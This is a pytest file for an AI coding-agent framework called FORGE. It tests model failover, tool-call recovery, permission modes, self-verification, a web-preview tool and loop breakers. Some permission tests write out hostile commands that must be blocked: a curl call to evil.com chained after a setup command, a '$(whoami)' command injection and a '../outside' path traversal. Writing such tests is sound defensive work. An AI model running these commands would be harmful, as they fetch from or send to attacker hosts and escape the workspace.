import json
from types import SimpleNamespace
from forge.orchestrator.router import ModelRouter
from forge.orchestrator.loop import AgentLoop, recover_dangling_tool_calls


def _mock_text_response(content: str, tokens: int = 50):
    msg = SimpleNamespace(
        content=content,
        tool_calls=None,
        model_dump=lambda: {"role": "assistant", "content": content, "annotations": []},
    )
    return SimpleNamespace(
        choices=[SimpleNamespace(message=msg)],
        usage=SimpleNamespace(total_tokens=tokens, prompt_tokens=20),
    )


def test_router_sanitizes_provider_specific_fields_on_failover(monkeypatch):
    seen_calls: list[tuple[str, list[dict]]] = []

    def fake_completion(**kwargs):
        seen_calls.append((kwargs["model"], kwargs["messages"]))
        if kwargs["model"].startswith("openai/"):
            raise RuntimeError("429 rate limit")
        return _mock_text_response("Recovered on Groq")

    monkeypatch.setattr("litellm.completion", fake_completion)
    monkeypatch.setattr("litellm.completion_cost", lambda completion_response: 0.001)
    monkeypatch.setattr("time.sleep", lambda _: None)

    router = ModelRouter(
        models=["openai/gpt-4o-mini", "groq/llama-3.3-70b-versatile"],
        max_retries=1,
    )
    messages = [
        {"role": "system", "content": "You are FORGE.", "provider_specific_fields": {"x": 1}},
        {"role": "user", "content": "Hello", "name": "alice"},
        {
            "role": "assistant",
            "content": None,
            "annotations": [{"type": "url_citation"}],
            "refusal": None,
            "audio": None,
            "function_call": None,
            "provider_specific_fields": {"cache_control": "ephemeral"},
            "tool_calls": [
                {
                    "id": "call_1",
                    "type": "function",
                    "provider_specific_fields": {"extra": True},
                    "function": {"name": "Read", "arguments": '{"path": "a.py"}', "strict": True},
                }
            ],
        },
        {"role": "tool", "tool_call_id": "call_1", "content": "ok", "annotations": []},
        {
            "role": "assistant",
            "content": "Done",
            "annotations": [],
            "refusal": None,
            "tool_calls": None,
        },
    ]

    resp = router.chat(messages)
    assert resp.choices[0].message.content == "Recovered on Groq"
    assert [m for m, _ in seen_calls] == ["openai/gpt-4o-mini", "groq/llama-3.3-70b-versatile"]

    allowed_keys = {"role", "content", "tool_calls", "tool_call_id", "name"}
    for _, sent_msgs in seen_calls:
        for msg in sent_msgs:
            assert set(msg.keys()).issubset(allowed_keys)
            for forbidden in ("annotations", "refusal", "audio", "function_call", "provider_specific_fields"):
                assert forbidden not in msg
        assert sent_msgs[2]["tool_calls"] == [
            {
                "id": "call_1",
                "type": "function",
                "function": {"name": "Read", "arguments": '{"path": "a.py"}'},
            }
        ]
        assert "tool_calls" not in sent_msgs[4]


def test_loop_recovers_dangling_tool_calls_after_interrupt_and_on_resume(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr("forge.sandbox.guard.WORKSPACE_ROOT", tmp_path)
    monkeypatch.setattr("forge.state.session.SESSION_FILE", tmp_path / ".forge" / "last_session.json")
    monkeypatch.setattr("forge.state.checkpoints.TURN_ARCHIVE_FILE", tmp_path / ".forge" / "turns.json")
    monkeypatch.setattr("forge.orchestrator.loop.TELEMETRY_FILE", tmp_path / ".forge" / "telemetry.jsonl")
    monkeypatch.setattr("forge.state.telemetry.TRANSCRIPT_FILE", tmp_path / ".forge" / "transcript.jsonl")

    # 1. Interrupted mid-tool execution leaves no dangling tool_calls before next turn
    router = ModelRouter(models=["mock/model"])
    tool_call_resp = SimpleNamespace(
        choices=[
            SimpleNamespace(
                message=SimpleNamespace(
                    content="",
                    tool_calls=[
                        SimpleNamespace(id="tc_ok", function=SimpleNamespace(name="TodoRead", arguments="{}")),
                        SimpleNamespace(id="tc_esc", function=SimpleNamespace(name="TodoRead", arguments="{}")),
                    ],
                    model_dump=lambda: {
                        "role": "assistant",
                        "content": "",
                        "annotations": [],
                        "tool_calls": [
                            {"id": "tc_ok", "type": "function", "function": {"name": "TodoRead", "arguments": "{}"}},
                            {"id": "tc_esc", "type": "function", "function": {"name": "TodoRead", "arguments": "{}"}},
                        ],
                    },
                )
            )
        ],
        usage=SimpleNamespace(total_tokens=25),
    )

    seen_on_next_turn: list[list[dict]] = []

    def fake_chat(msgs, tools=None, **kwargs):
        if len(seen_on_next_turn) == 0 and not any(m.get("role") == "tool" for m in msgs):
            return tool_call_resp
        seen_on_next_turn.append([dict(m) for m in msgs])
        return _mock_text_response("Recovered cleanly")

    call_count = {"n": 0}

    def fake_execute_tool(name, args_json, cancel_event=None):
        call_count["n"] += 1
        if call_count["n"] == 2:
            raise InterruptedError("Esc pressed mid-tool")
        return json.dumps({"todos": []})

    monkeypatch.setattr(router, "chat", fake_chat)
    monkeypatch.setattr("forge.orchestrator.loop.execute_tool", fake_execute_tool)

    loop = AgentLoop(router=router, auto_verify=False)
    interrupted_reply = loop.run_turn("Do two tools")
    assert "Interrupted via Esc" in interrupted_reply

    # Both tc_ok and tc_esc must have matching tool messages right after the assistant message
    tool_msgs = [m for m in loop.messages if m.get("role") == "tool"]
    assert [m["tool_call_id"] for m in tool_msgs] == ["tc_ok", "tc_esc"]
    assert "interrupted" in tool_msgs[1]["content"]

    # Next turn runs cleanly with valid tool message history
    next_reply = loop.run_turn("Continue")
    assert next_reply == "Recovered cleanly"
    assert len(seen_on_next_turn) == 1

    # 2. Resumed session with mid-history dangling tool_calls (e.g. from older crash) is repaired in run_turn()
    resumed_loop = AgentLoop(router=router, auto_verify=False)
    resumed_loop.messages = [
        {"role": "system", "content": "sys"},
        {"role": "user", "content": "make site"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                {"id": "tc_lost", "type": "function", "function": {"name": "Write", "arguments": "{}"}}
            ],
        },
        {"role": "user", "content": "resume please"},
    ]
    seen_on_next_turn.clear()
    resumed_reply = resumed_loop.run_turn("Finish up")
    assert resumed_reply == "Recovered cleanly"
    roles_and_ids = [(m.get("role"), m.get("tool_call_id")) for m in seen_on_next_turn[0]]
    assert roles_and_ids == [
        ("system", None),
        ("user", None),
        ("assistant", None),
        ("tool", "tc_lost"),
        ("user", None),
        ("user", None),
    ]


def test_recover_dangling_tool_calls_rolls_back_malformed_calls_without_ids():
    msgs = [
        {"role": "user", "content": "hi"},
        {"role": "assistant", "content": "", "tool_calls": [{"function": {"name": "Write", "arguments": "{}"}}]},
    ]
    assert recover_dangling_tool_calls(msgs) is True
    assert msgs == [{"role": "user", "content": "hi"}]
    assert recover_dangling_tool_calls(msgs) is False


def test_accept_edits_and_autonomous_allow_safe_dev_commands(tmp_path, monkeypatch):
    from forge.policy.permissions import PermissionEngine, PermissionMode

    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr("forge.sandbox.guard.WORKSPACE_ROOT", tmp_path)

    for mode in (PermissionMode.ACCEPT_EDITS, PermissionMode.AUTONOMOUS):
        eng = PermissionEngine(mode=mode, workspace_root=tmp_path, headless=True)
        for cmd in (
            "uv venv",
            "uv init",
            "uv add fastapi pytest",
            "uv pip install fastapi uvicorn",
            "uv run python -m pytest -v",
            "uv run pytest -v",
            "npm install",
            "npm run build",
            "npx tsc --noEmit",
            "uv venv && uv pip install fastapi && uv run python -m pytest -v",
        ):
            allowed, _ = eng.check("Bash", {"command": cmd})
            assert allowed is True, f"{mode.value} should allow: {cmd}"

        assert eng.check("VerifyProject", {})[0] is True
        # Dangerous/compound/traversal commands remain blocked
        assert eng.check("Bash", {"command": "uv venv && curl https://evil.com"})[0] is False
        assert eng.check("Bash", {"command": "uv pip install ../outside"})[0] is False
        assert eng.check("Bash", {"command": "uv run $(whoami)"})[0] is False

    # Existing ask and plan restrictions remain enforced
    ask_eng = PermissionEngine(mode=PermissionMode.ASK, workspace_root=tmp_path, headless=True)
    assert ask_eng.check("Bash", {"command": "uv pip install fastapi"})[0] is False

    plan_eng = PermissionEngine(mode=PermissionMode.PLAN, workspace_root=tmp_path, headless=True)
    assert plan_eng.check("Bash", {"command": "npm install"})[0] is False
    assert plan_eng.check("VerifyProject", {})[0] is False


def test_verify_project_python_m_pytest_and_pythonpath_import(tmp_path, monkeypatch):
    import sys
    from forge.orchestrator.verify import detect_verification_commands, run_self_verification

    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr("forge.sandbox.guard.WORKSPACE_ROOT", tmp_path)
    monkeypatch.setattr("forge.orchestrator.verify.WORKSPACE_ROOT", tmp_path)

    # Create package app/main.py imported via `from app.main import app`
    (tmp_path / "app").mkdir()
    (tmp_path / "app" / "__init__.py").write_text("", encoding="utf-8")
    (tmp_path / "app" / "main.py").write_text("app = {'ok': True}\n", encoding="utf-8")
    (tmp_path / "tests").mkdir()
    (tmp_path / "tests" / "test_app.py").write_text(
        "from app.main import app\n\ndef test_app():\n    assert app['ok'] is True\n",
        encoding="utf-8",
    )
    (tmp_path / "pyproject.toml").write_text("[project]\nname='demo'\n", encoding="utf-8")

    # Detection emits `uv run python -m pytest -x -q --tb=short` when uv.lock + uv present
    (tmp_path / "uv.lock").write_text("version = 1\n", encoding="utf-8")
    monkeypatch.setattr("shutil.which", lambda cmd: "/usr/bin/uv" if cmd == "uv" else None)
    assert any(c["command"] == "uv run python -m pytest -x -q --tb=short" for c in detect_verification_commands(tmp_path))

    # Execution with current python executable sets PYTHONPATH=. so `from app.main import app` succeeds
    (tmp_path / "uv.lock").unlink()
    monkeypatch.setattr("shutil.which", lambda _: None)
    monkeypatch.setattr("forge.orchestrator.verify._resolve_venv_python", lambda root: sys.executable)
    report = run_self_verification()
    assert report["all_passed"] is True
    assert report["status"] == "green"
    assert any("-m pytest -x -q --tb=short" in r["command"] and r["exit_code"] == 0 for r in report["results"])


def test_agent_loop_prompt_contains_autonomous_and_webapp_blueprint():
    router = ModelRouter(models=["mock/model"])
    agent = AgentLoop(router=router)
    assert agent.max_turns >= 35
    sys_prompt = agent.messages[0]["content"]
    assert "NEVER paste code in chat" in sys_prompt
    assert "uv venv" in sys_prompt
    assert "touch" in sys_prompt
    assert "BaseModel" in sys_prompt
    assert "SQLAlchemy" in sys_prompt
    assert "Modern Web App Craftsmanship Blueprint" in sys_prompt
    assert "After every Edit/Write on code files, you MUST run VerifyProject" in sys_prompt
    assert "preserve ALL existing imports" in sys_prompt
    assert "SyntaxError" in sys_prompt
    assert "dark-mode" in sys_prompt
    assert "KPI" in sys_prompt
    assert "VerifyProject" in sys_prompt
    assert "PreviewWebApp" in sys_prompt


def test_streaming_tui_caps_items_and_uses_bounded_cyan_live(tmp_path, monkeypatch):
    from io import StringIO
    from rich.console import Console
    from forge.interface.tui import StreamingTUI

    monkeypatch.setattr("forge.tools.web_and_todo_tools.TODO_FILE", tmp_path / "todos.json")
    (tmp_path / "todos.json").write_text(
        json.dumps([{"content": f"Task {i}", "status": "pending"} for i in range(1, 8)]),
        encoding="utf-8",
    )

    tui = StreamingTUI(console=Console(file=StringIO(), height=24))
    assert tui.refresh_hz == 30
    for i in range(1, 8):
        tui.on_event("tool_call", {"tool": f"Tool{i}"})

    panel = tui.render_panel()
    assert panel.border_style == "cyan"
    assert "cyan" in str(panel.title)
    rendered = "\n".join(str(p) for p in panel.renderable.renderables)
    assert "Tool4" in rendered and "Tool7" in rendered
    assert "Tool1" not in rendered and "Tool3" not in rendered
    assert "Task 4" in rendered and "Task 7" in rendered
    assert "Task 1" not in rendered and "Task 3" not in rendered

    live_kwargs = {}

    class FakeLive:
        def __init__(self, *args, **kwargs):
            live_kwargs.update(kwargs)

        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

        def update(self, *args, **kwargs):
            pass

    monkeypatch.setattr("forge.interface.tui.Live", FakeLive)
    assert tui.run_with_live(lambda: "ok") == "ok"
    assert live_kwargs["refresh_per_second"] == 30
    assert live_kwargs["vertical_overflow"] == "ellipsis"


def test_python_ast_syntax_guard_on_write_edit_and_multiedit(tmp_path, monkeypatch):
    from forge.tools.file_tools import write_file, edit_file, multi_edit_file

    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr("forge.sandbox.guard.WORKSPACE_ROOT", tmp_path)

    # 1. Write invalid Python triggers SYNTAX ERROR diagnostic with line, offset, snippet
    bad_write = write_file("tests/test_pos.py", "def test_ok():\n    assert assert 1 == 1\n", root=tmp_path)
    assert bad_write["status"] == "ok"
    assert bad_write["syntax_error"] is True
    assert bad_write["line"] == 2
    assert bad_write["offset"] >= 1
    assert "SYNTAX ERROR" in bad_write["warning"]
    assert "tests/test_pos.py" in bad_write["warning"]
    assert "assert assert" in bad_write["warning"]

    # 2. Edit fixing it clears syntax_error; Edit introducing SyntaxError catches it
    fixed_edit = edit_file("tests/test_pos.py", "assert assert 1 == 1", "assert 1 == 1", root=tmp_path)
    assert fixed_edit["status"] == "ok"
    assert "syntax_error" not in fixed_edit

    broken_edit = edit_file("tests/test_pos.py", "assert 1 == 1", "if True\n    pass", root=tmp_path)
    assert broken_edit["syntax_error"] is True
    assert broken_edit["line"] == 2

    # 3. MultiEdit introducing SyntaxError catches it too
    bad_multi = multi_edit_file(
        "tests/test_pos.py",
        [{"old_string": "if True\n    pass", "new_string": "x = ("}],
        root=tmp_path,
    )
    assert bad_multi["syntax_error"] is True
    assert "SYNTAX ERROR" in bad_multi["warning"]

    # 4. Non-.py file does not trigger Python AST guard
    md_res = write_file("notes.md", "if True invalid python (((\n", root=tmp_path)
    assert md_res["status"] == "ok"
    assert "syntax_error" not in md_res

    # 5. Static FastAPI Session without Depends() guardrail
    bad_fastapi = write_file(
        "app/main.py",
        "from fastapi import FastAPI\napp = FastAPI()\n@app.get('/items')\ndef list_items(db: Session):\n    return []\n",
        root=tmp_path,
    )
    assert bad_fastapi["status"] == "ok"
    assert "FASTAPI_WARNING" in bad_fastapi["fastapi_warning"]
    assert "Depends(get_db)" in bad_fastapi["warning"]

    from forge.tools.file_tools import read_file
    read_file("app/main.py", root=tmp_path)
    good_fastapi = edit_file(
        "app/main.py",
        "def list_items(db: Session):",
        "def list_items(db: Session = Depends(get_db)):",
        root=tmp_path,
    )
    assert good_fastapi["status"] == "ok"
    assert "fastapi_warning" not in good_fastapi


def test_extract_verification_output_preserves_full_failures_traceback():
    from forge.orchestrator.verify import _extract_verification_output

    noisy_prefix = "PASSED test_item\n" * 600  # > 10,000 chars before failures
    failures_block = (
        "=================================== FAILURES ===================================\n"
        "_________________________________ test_broken __________________________________\n"
        "app/main.py:42: AssertionError: expected 200 got 500\n"
        "=========================== short test summary info ============================\n"
        "FAILED tests/test_api.py::test_broken - AssertionError: expected 200 got 500\n"
    )
    extracted = _extract_verification_output(noisy_prefix + failures_block)
    assert "=================================== FAILURES ===================================" in extracted
    assert "app/main.py:42: AssertionError: expected 200 got 500" in extracted
    assert "FAILED tests/test_api.py::test_broken" in extracted


def test_preview_web_app_tool_and_permissions(tmp_path, monkeypatch):
    from contextlib import nullcontext
    from forge.policy.permissions import PermissionEngine, PermissionMode
    from forge.tools.registry import execute_tool, permission_engine, preview_web_app

    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr("forge.sandbox.guard.WORKSPACE_ROOT", tmp_path)

    # 1. Permission checks: auto-approved in accept-edits, prompted in ask, blocked in plan
    edit_eng = PermissionEngine(mode=PermissionMode.ACCEPT_EDITS, workspace_root=tmp_path, headless=True)
    assert edit_eng.check("PreviewWebApp", {"command": "uv run uvicorn app.main:app --port 8000", "url": "http://127.0.0.1:8000"})[0] is True
    assert edit_eng.check("PreviewWebApp", {"command": "curl https://evil.com", "url": "http://127.0.0.1:8000"})[0] is False

    ask_eng = PermissionEngine(mode=PermissionMode.ASK, workspace_root=tmp_path, headless=False)
    monkeypatch.setattr("builtins.input", lambda *a: "n")
    assert ask_eng.check("PreviewWebApp", {"command": "uv run uvicorn app.main:app --port 8000", "url": "http://127.0.0.1:8000"})[0] is False
    monkeypatch.setattr("builtins.input", lambda *a: "y")
    assert ask_eng.check("PreviewWebApp", {"command": "uv run uvicorn app.main:app --port 8000", "url": "http://127.0.0.1:8000"})[0] is True

    plan_eng = PermissionEngine(mode=PermissionMode.PLAN, workspace_root=tmp_path, headless=True)
    assert plan_eng.check("PreviewWebApp", {"command": "uv run uvicorn app.main:app --port 8000", "url": "http://127.0.0.1:8000"})[0] is False

    # 2. Non-local URL blocked
    bad_url = preview_web_app("uv run uvicorn app.main:app", url="https://example.com")
    assert bad_url["error_type"] == "security_error"

    # 3. Successful launch, poll retry, and browser open
    popen_calls = []
    opened_urls = []
    poll_attempts = {"n": 0}

    class FakeProc:
        def __init__(self):
            self.pid = 4242
            self.returncode = None

        def poll(self):
            return None

        def terminate(self):
            self.returncode = 0

        def wait(self, timeout=2):
            return 0

    def fake_popen(cmd, **kwargs):
        popen_calls.append((cmd, kwargs))
        return FakeProc()

    def fake_urlopen(req_url, timeout=1.5):
        poll_attempts["n"] += 1
        if poll_attempts["n"] == 1:
            raise OSError("connection refused yet")
        return nullcontext()

    # 3. Successful launch, stale-port cleanup, poll retry, and browser open
    port_killed = []
    monkeypatch.setattr("forge.tools.registry._terminate_listener_on_port", lambda port: port_killed.append(port))
    monkeypatch.setattr("forge.tools.registry.subprocess.Popen", fake_popen)
    monkeypatch.setattr("forge.tools.registry.urllib.request.urlopen", fake_urlopen)
    monkeypatch.setattr("forge.tools.registry.webbrowser.open", lambda u: opened_urls.append(u) or True)
    monkeypatch.setattr("forge.tools.registry.time.sleep", lambda _: None)

    permission_engine.set_mode(PermissionMode.ACCEPT_EDITS)
    res_json = execute_tool(
        "PreviewWebApp",
        json.dumps({"command": "uv run uvicorn app.main:app --port 8000", "url": "http://127.0.0.1:8000", "wait_seconds": 3}),
    )
    res = json.loads(res_json)
    assert res["status"] == "running"
    assert res["url"] == "http://127.0.0.1:8000"
    assert res["pid"] == 4242
    assert port_killed == [8000]
    assert opened_urls == ["http://127.0.0.1:8000"]
    assert popen_calls[0][1]["cwd"] == str(tmp_path)

    # 4. Timeout diagnostic when server never becomes reachable
    ticks = iter([0.0, 0.0, 10.0])
    monkeypatch.setattr("forge.tools.registry.time.monotonic", lambda: next(ticks, 10.0))
    monkeypatch.setattr("forge.tools.registry.urllib.request.urlopen", lambda *a, **kw: (_ for _ in ()).throw(OSError("down")))
    monkeypatch.setattr("forge.tools.shell_tool._terminate_process_tree", lambda p: None)
    timeout_res = preview_web_app("uv run uvicorn app.main:app", url="http://127.0.0.1:8000", wait_seconds=1)
    assert timeout_res["error_type"] == "preview_timeout"
    assert "did not respond" in timeout_res["error"]

    permission_engine.set_mode(PermissionMode.ASK)


def test_concise_verify_output_and_duplicate_read_output_guard(tmp_path, monkeypatch):
    from forge.orchestrator.verify import _format_verification_output
    from forge.tools.registry import execute_tool, get_all_tool_schemas

    # 1. Passing pytest output returns concise summary only
    passing_raw = "collected 2 items\ntests/test_a.py::test_1 PASSED\ntests/test_a.py::test_2 PASSED\n==== 2 passed in 1.10s ====\n"
    assert _format_verification_output(passing_raw, passed=True) == "2 passed in 1.10s"

    # Failing output strips passing prefix and keeps FAILURES
    failing_raw = ("tests/test_a.py::test_ok PASSED\n" * 400) + "=== FAILURES ===\nAssertionError on line 10\n=== 1 failed in 0.5s ==="
    formatted_fail = _format_verification_output(failing_raw, passed=False)
    assert formatted_fail.startswith("=== FAILURES ===")
    assert "AssertionError on line 10" in formatted_fail

    # 2. PreviewWebApp is registered in active tool schemas
    schema_names = {s["function"]["name"] for s in get_all_tool_schemas()}
    assert "PreviewWebApp" in schema_names

    # 3. Never allow ReadOutput more than once for the same output_id
    from forge.tools.registry import _SEEN_READ_OUTPUT_IDS
    _SEEN_READ_OUTPUT_IDS.clear()
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr("forge.context.loader.OUTPUT_ARCHIVE_DIR", tmp_path / ".forge" / "outputs")
    (tmp_path / ".forge" / "outputs").mkdir(parents=True, exist_ok=True)
    (tmp_path / ".forge" / "outputs" / "out_abc.txt").write_text("hello output", encoding="utf-8")
    (tmp_path / ".forge" / "outputs" / "out_def.txt").write_text("second output", encoding="utf-8")

    first = json.loads(execute_tool("ReadOutput", json.dumps({"output_id": "out_abc"})))
    assert first["content"] == "hello output"

    dup = json.loads(execute_tool("ReadOutput", json.dumps({"output_id": "out_abc"})))
    assert dup["error"] == "LOOP_BREAKER_TRIGGERED"
    assert dup["error_type"] == "duplicate_read_output"

    execute_tool("TodoRead", "{}")
    still_blocked = json.loads(execute_tool("ReadOutput", json.dumps({"output_id": "out_abc"})))
    assert still_blocked["error"] == "LOOP_BREAKER_TRIGGERED"

    different_id = json.loads(execute_tool("ReadOutput", json.dumps({"output_id": "out_def"})))
    assert different_id["content"] == "second output"


def test_loop_breaker_on_repeated_non_unique_match_and_identical_calls(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr("forge.sandbox.guard.WORKSPACE_ROOT", tmp_path)
    monkeypatch.setattr("forge.state.session.SESSION_FILE", tmp_path / ".forge" / "last_session.json")
    monkeypatch.setattr("forge.state.checkpoints.TURN_ARCHIVE_FILE", tmp_path / ".forge" / "turns.json")
    monkeypatch.setattr("forge.orchestrator.loop.TELEMETRY_FILE", tmp_path / ".forge" / "telemetry.jsonl")
    monkeypatch.setattr("forge.state.telemetry.TRANSCRIPT_FILE", tmp_path / ".forge" / "transcript.jsonl")
    monkeypatch.setattr("forge.orchestrator.loop.time.sleep", lambda _: None)

    # Verify FastAPI Depends(get_db) + warning rule in prompt
    router = ModelRouter(models=["mock/model"])
    prompt_check = AgentLoop(router=router, auto_verify=False)
    sys_prompt = prompt_check.messages[0]["content"]
    assert "db: Session = Depends(get_db)" in sys_prompt
    assert "deprecation warnings" in sys_prompt

    def make_tc(tc_id, name, args_dict):
        return SimpleNamespace(
            choices=[
                SimpleNamespace(
                    message=SimpleNamespace(
                        content="",
                        tool_calls=[
                            SimpleNamespace(
                                id=tc_id,
                                function=SimpleNamespace(name=name, arguments=json.dumps(args_dict)),
                            )
                        ],
                        model_dump=lambda: {
                            "role": "assistant",
                            "content": "",
                            "tool_calls": [
                                {"id": tc_id, "type": "function", "function": {"name": name, "arguments": json.dumps(args_dict)}}
                            ],
                        },
                    )
                )
            ],
            usage=SimpleNamespace(total_tokens=20),
        )

    # 1. Hard Dispatch Guard: 2 Edit non_unique_match failures on same file block 3rd Edit call
    step_calls = {"n": 0}
    exec_calls = {"n": 0}
    seen_tools_arg = []

    def fake_chat_edit_loop(msgs, tools=None, **kwargs):
        seen_tools_arg.append([t["function"]["name"] for t in (tools or [])])
        step_calls["n"] += 1
        if step_calls["n"] <= 3:
            return make_tc(f"e{step_calls['n']}", "Edit", {"path": "app.py", "old_string": f"x = {step_calls['n']}", "new_string": "y = 1"})
        return _mock_text_response("Used Write instead")

    def fake_exec_edit(name, args, cancel_event=None):
        exec_calls["n"] += 1
        return json.dumps({"error": "non unique", "error_type": "non_unique_match"})

    monkeypatch.setattr(router, "chat", fake_chat_edit_loop)
    monkeypatch.setattr("forge.orchestrator.loop.execute_tool", fake_exec_edit)

    loop1 = AgentLoop(router=router, auto_verify=False)
    assert loop1.run_turn("Fix app.py") == "Used Write instead"
    assert "PreviewWebApp" in seen_tools_arg[0]
    assert exec_calls["n"] == 2  # 3rd Edit was blocked by Hard Dispatch Guard
    breaker_msgs = [m for m in loop1.messages if m.get("role") == "tool" and "LOOP_BREAKER_TRIGGERED" in str(m.get("content", ""))]
    assert len(breaker_msgs) == 1
    assert "Stop repeating Edit on app.py" in breaker_msgs[0]["content"]

    # 2. Hard Dispatch Guard: 3rd consecutive identical (tool_name, serialized_args) call is blocked
    step_calls["n"] = 0
    exec_calls["n"] = 0

    def fake_chat_repeat_read(msgs, tools=None, **kwargs):
        step_calls["n"] += 1
        if step_calls["n"] <= 3:
            return make_tc(f"r{step_calls['n']}", "Read", {"path": "app.py"})
        return _mock_text_response("Proceeded to VerifyProject")

    monkeypatch.setattr(router, "chat", fake_chat_repeat_read)
    monkeypatch.setattr(
        "forge.orchestrator.loop.execute_tool",
        lambda name, args, cancel_event=None: (exec_calls.__setitem__("n", exec_calls["n"] + 1) or json.dumps({"content": "1: x"})),
    )

    loop2 = AgentLoop(router=router, auto_verify=False)
    assert loop2.run_turn("Read app") == "Proceeded to VerifyProject"
    assert exec_calls["n"] == 1  # 2nd identical Read returns anti-loop hint, 3rd hits Hard Dispatch Guard
    dup_read_msgs = [m for m in loop2.messages if m.get("role") == "tool" and "File already read above" in str(m.get("content", ""))]
    assert len(dup_read_msgs) == 1
    breaker_msgs2 = [m for m in loop2.messages if m.get("role") == "tool" and "LOOP_BREAKER_TRIGGERED" in str(m.get("content", ""))]
    assert len(breaker_msgs2) == 1
    assert "Stop repeating Read on app.py" in breaker_msgs2[0]["content"]


def test_router_rate_limit_exponential_backoff_and_retry_after(monkeypatch):
    import litellm

    sleeps: list[float] = []
    attempts = {"n": 0}

    def fake_completion(**kwargs):
        attempts["n"] += 1
        if attempts["n"] == 1:
            raise litellm.RateLimitError(
                message="429 TPM exceeded",
                llm_provider="openai",
                model="openai/gpt-4o-mini",
            )
        if attempts["n"] == 2:
            exc = litellm.RateLimitError(
                message="429 rate limit",
                llm_provider="openai",
                model="openai/gpt-4o-mini",
            )
            exc.response = SimpleNamespace(headers={"Retry-After": "6.5"})
            raise exc
        if attempts["n"] == 3:
            raise litellm.RateLimitError(
                message="429 RPM",
                llm_provider="openai",
                model="openai/gpt-4o-mini",
            )
        return _mock_text_response("Recovered after RateLimitError")

    monkeypatch.setattr("litellm.completion", fake_completion)
    monkeypatch.setattr("litellm.completion_cost", lambda completion_response: 0.001)
    monkeypatch.setattr("forge.orchestrator.router.time.sleep", lambda s: sleeps.append(s))

    router = ModelRouter(models=["openai/gpt-4o-mini"])
    assert router.max_retries == 4
    resp = router.chat([{"role": "user", "content": "hi"}])
    assert resp.choices[0].message.content == "Recovered after RateLimitError"
    assert attempts["n"] == 4
    assert 2.0 <= sleeps[0] <= 2.5
    assert sleeps[1] == 6.5
    assert 8.0 <= sleeps[2] <= 8.5


def test_prune_old_tool_outputs_and_step_pacing(tmp_path, monkeypatch):
    from forge.orchestrator.loop import prune_old_tool_outputs

    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr("forge.sandbox.guard.WORKSPACE_ROOT", tmp_path)
    monkeypatch.setattr("forge.state.session.SESSION_FILE", tmp_path / ".forge" / "last_session.json")
    monkeypatch.setattr("forge.state.checkpoints.TURN_ARCHIVE_FILE", tmp_path / ".forge" / "turns.json")
    monkeypatch.setattr("forge.orchestrator.loop.TELEMETRY_FILE", tmp_path / ".forge" / "telemetry.jsonl")
    monkeypatch.setattr("forge.state.telemetry.TRANSCRIPT_FILE", tmp_path / ".forge" / "transcript.jsonl")

    # 1. Sliding-window pruning unit check: keeps 4 newest in full, prunes older >200 chars
    msgs = [
        {"role": "system", "content": "sys"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                {"id": f"tc_{i}", "type": "function", "function": {"name": "Read", "arguments": "{}"}}
                for i in range(6)
            ],
        },
    ]
    for i in range(6):
        msgs.append({"role": "tool", "tool_call_id": f"tc_{i}", "content": f"tool_{i}_" + ("x" * 500)})

    pruned_count = prune_old_tool_outputs(msgs, keep_recent=4, max_chars=200)
    assert pruned_count == 2
    assert "[pruned earlier Read output]" in msgs[2]["content"]
    assert len(msgs[2]["content"]) <= 200
    assert "[pruned earlier Read output]" in msgs[3]["content"]
    assert len(msgs[3]["content"]) <= 200
    for idx in range(4, 8):
        assert "[pruned earlier" not in msgs[idx]["content"]
        assert len(msgs[idx]["content"]) > 500

    # 2. AgentLoop runs prune_old_tool_outputs(keep_recent=2) with no artificial sleep pacing
    router = ModelRouter(models=["mock/model"])
    sleeps: list[float] = []
    monkeypatch.setattr("forge.orchestrator.loop.time.sleep", lambda s: sleeps.append(s))

    step = {"n": 0}
    seen_msgs_step2: list[dict] = []

    def fake_chat(call_msgs, tools=None, **kwargs):
        step["n"] += 1
        if step["n"] == 1:
            return SimpleNamespace(
                choices=[
                    SimpleNamespace(
                        message=SimpleNamespace(
                            content="",
                            tool_calls=[
                                SimpleNamespace(id="new_tc", function=SimpleNamespace(name="TodoRead", arguments="{}"))
                            ],
                            model_dump=lambda: {
                                "role": "assistant",
                                "content": "",
                                "tool_calls": [
                                    {"id": "new_tc", "type": "function", "function": {"name": "TodoRead", "arguments": "{}"}}
                                ],
                            },
                        )
                    )
                ],
                usage=SimpleNamespace(total_tokens=10),
            )
        seen_msgs_step2.extend(call_msgs)
        return _mock_text_response("Done after pruning")

    monkeypatch.setattr(router, "chat", fake_chat)
    monkeypatch.setattr("forge.orchestrator.loop.execute_tool", lambda *a, **kw: json.dumps({"ok": True}))

    loop = AgentLoop(router=router, auto_verify=False)
    # Pre-seed 4 old oversized tool outputs so step 2 has 5 total (>2 kept)
    for i in range(4):
        loop.messages.append({"role": "tool", "tool_call_id": f"old_{i}", "content": f"old_{i}_" + ("y" * 400)})

    assert loop.run_turn("Proceed") == "Done after pruning"
    assert sleeps == []
    pruned_in_step2 = [m for m in seen_msgs_step2 if m.get("role") == "tool" and "[pruned earlier " in str(m.get("content", ""))]
    assert len(pruned_in_step2) == 3
    assert [m["tool_call_id"] for m in pruned_in_step2] == ["old_0", "old_1", "old_2"]


def test_tui_descriptive_labels_live_progress_todos_and_completion_banner(tmp_path, monkeypatch):
    from io import StringIO
    from rich.console import Console
    from forge.interface.tui import StreamingTUI, format_tool_label

    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr("forge.sandbox.guard.WORKSPACE_ROOT", tmp_path)
    monkeypatch.setattr("forge.state.session.SESSION_FILE", tmp_path / ".forge" / "last_session.json")
    monkeypatch.setattr("forge.state.checkpoints.TURN_ARCHIVE_FILE", tmp_path / ".forge" / "turns.json")
    monkeypatch.setattr("forge.orchestrator.loop.TELEMETRY_FILE", tmp_path / ".forge" / "telemetry.jsonl")
    monkeypatch.setattr("forge.state.telemetry.TRANSCRIPT_FILE", tmp_path / ".forge" / "transcript.jsonl")
